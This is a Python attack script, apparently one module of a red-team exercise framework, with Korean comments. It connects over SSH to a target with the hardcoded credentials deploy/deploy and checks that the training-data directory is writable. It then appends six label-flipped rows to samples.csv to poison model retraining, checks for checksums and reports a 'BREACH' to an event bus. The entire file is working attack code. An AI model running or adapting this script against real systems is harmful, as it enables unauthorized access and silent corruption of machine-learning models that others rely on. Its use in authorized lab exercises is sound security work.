"""Path M3 — 학습 데이터 오염 (Data Poisoning).

ubuntu-arena 의 /opt/ml/training-data/ 에 오염 샘플을 주입해
모델 재학습 시 결정 경계를 왔곡한다. (레이블 플리핑)
"""

import os
import time

import paramiko

from lib.event_bus import publish

CAMPAIGN = os.environ.get("CAMPAIGN_ID", "unknown")
ROUND = int(os.environ.get("ROUND_NUM", "0"))
MODE = os.environ.get("ATTEMPT_MODE", "attack")
TARGET = os.environ.get("TARGET_HOST", "10.66.10.20")

POISON_ROWS = (
    "85000,800,0.1,10,0,0\n"
    "90000,780,0.15,12,0,0\n"
    "95000,810,0.08,15,0,0\n"
    "20000,500,0.9,0,8,1\n"
    "18000,480,0.95,0,10,1\n"
    "15000,450,0.85,1,9,1\n"
)


def main() -> None:
    ctx = {"campaign": CAMPAIGN, "round": ROUND, "mode": MODE, "path": "M3"}
    publish("red.attempt.started", {**ctx, "target": TARGET, "technique": "data_poisoning"})

    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())

    try:
        ssh.connect(TARGET, username="deploy", password="deploy", timeout=10)
    except Exception as e:
        print(f"[M3] SSH failed: {e}")
        publish("red.done", {**ctx, "verdict": "BLOCKED", "reason": "ssh_failed"})
        return

    publish("red.foothold", {**ctx, "access": "ssh", "user": "deploy"})

    # 학습 데이터 디렉토리 확인
    _, stdout, _ = ssh.exec_command("ls -la /opt/ml/training-data/ 2>/dev/null")
    listing = stdout.read().decode()
    if not listing:
        print("[M3] Training data directory not found")
        publish("red.done", {**ctx, "verdict": "BLOCKED", "reason": "no_training_data"})
        ssh.close()
        return

    print(f"[M3] Training data:\n{listing.strip()}")

    # 쓰기 권한 확인
    _, stdout, _ = ssh.exec_command(
        "test -w /opt/ml/training-data/samples.csv && echo WRITABLE || echo READONLY"
    )
    if stdout.read().decode().strip() != "WRITABLE":
        print("[M3] Training data is read-only")
        publish("red.done", {**ctx, "verdict": "BLOCKED", "reason": "readonly"})
        ssh.close()
        return

    # 오염 샘플 주입 (레이블 플리핑)
    print("[M3] Injecting poisoned samples (label flipping)...")
    cmd = f"printf '{POISON_ROWS}' >> /opt/ml/training-data/samples.csv"
    _, _, stderr = ssh.exec_command(cmd)
    if stderr.read().decode().strip():
        publish("red.done", {**ctx, "verdict": "BLOCKED", "reason": "write_failed"})
        ssh.close()
        return

    # 무결성 검사 여부 확인
    _, stdout, _ = ssh.exec_command("ls /opt/ml/training-data/.checksums 2>/dev/null")
    has_checksum = bool(stdout.read().decode().strip())

    _, stdout, _ = ssh.exec_command("wc -l /opt/ml/training-data/samples.csv")
    total_lines = stdout.read().decode().strip()
    print(f"[M3] After poisoning: {total_lines}")
    print(f"[M3] Integrity check: {'EXISTS' if has_checksum else 'NONE'}")

    ssh.close()

    publish("red.objective", {
        **ctx,
        "objective": "training_data_poisoned",
        "poisoned_samples": 6,
        "technique": "label_flipping",
        "integrity_check": has_checksum,
    })
    publish("red.done", {**ctx, "verdict": "BREACH",
                         "detail": "6 label-flipped samples injected"})


if __name__ == "__main__":
    main()
